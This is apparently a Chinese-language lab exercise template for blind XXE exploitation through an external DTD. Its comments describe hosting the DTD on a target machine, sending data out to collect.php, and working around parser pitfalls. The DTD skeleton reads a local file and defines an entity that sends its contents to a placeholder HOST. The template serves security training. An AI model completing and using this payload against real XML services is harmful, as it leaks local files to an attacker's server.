# E3 盲 XXE · 外部 DTD 模板
#
# 用法：
#   1. 把下面的内容补完（把 PATH / HOST 换成真实的），提交到靶机的 host.php，
#      它会托管成 http://127.0.0.1/dtd/payload.dtd
#   2. 在 index.php 的 XML 里用 DOCTYPE 引用这个外部 DTD
#   3. 去 collect.php 看外带回来的数据（接收参数名固定是 d）
#
# 三个坑（自己踩一遍比看答案记得牢）：
#   · 参数实体在 DTD 里的写法是 %name; 用 &#x25; 表示 %，避免被提前解析
#   · 外带 URI 里出现 { } 空格 等字符会直接报 Invalid URI，
#     所以要先在 DTD 里做一次编码（PHP 的 filter 链能帮你）
#   · 光定义不引用，解析器不会去加载它，得有一次显式引用

<!ENTITY % file SYSTEM "file://PATH">
<!ENTITY % all "<!ENTITY send SYSTEM 'http://HOST/collect.php?d=DATA'>">
%all;
